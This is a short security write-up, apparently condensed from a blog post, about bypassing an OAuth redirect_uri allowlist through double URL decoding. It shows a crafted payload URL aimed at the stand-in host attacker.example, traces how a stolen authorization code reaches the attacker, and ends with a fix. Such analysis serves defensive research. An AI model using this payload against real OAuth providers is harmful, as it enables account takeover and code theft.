---
title: "Story of Abusing a Fully Secured redirect_uri in an OAuth Flow"
date: 2026-12-29
source: "https://blog.voorivex.team/story-of-abusing-a-fully-secured-redirect-uri-in-an-oauth-flow"
vuln: auth
tags: [oauth, redirect-uri, double-decode, parser-differential, account-takeover]
---

# OAuth redirect_uri allowlist bypass via double decoding

Precondition: provider validates `redirect_uri` host after one decode, then a function decodes again before 301 redirect (`Location: ...?code=<code>&state=...`). Standard tricks (`?/#` path, domain substitution, `@` userinfo, concatenation, backslash) rejected.
Fuzz encoded bytes/pairs at host/path positions (`%FUZZ`, `%FUZZ%FUZZ`, `%25FUZZ%FUZZ`); found double-encoded `#` + `@`:
```text
https://attacker.example%2523%40allowed.example/api/bin/openid/login
```
First decode (validator): `https://attacker.example%23@allowed.example/api/bin/openid/login` -> username `attacker.example%23`, host `allowed.example`, path `/api/bin/openid/login`; host allowlist passes.
Second decode (before 301): `https://attacker.example#@allowed.example/api/bin/openid/login?code=AUTH_CODE&state=...` -> browser host `attacker.example`, remainder in fragment; attacker page reads `location.hash` / receives code.
`%2523` -> `%23` -> `#`; `%40` is `@`. Same vulnerable shape: `header("Location: " . urldecode($next))` after host validation.
Fix: decode exactly once, parse/validate final URL immediately before redirect, reject userinfo/encoded delimiters/control chars, never decode again after validation.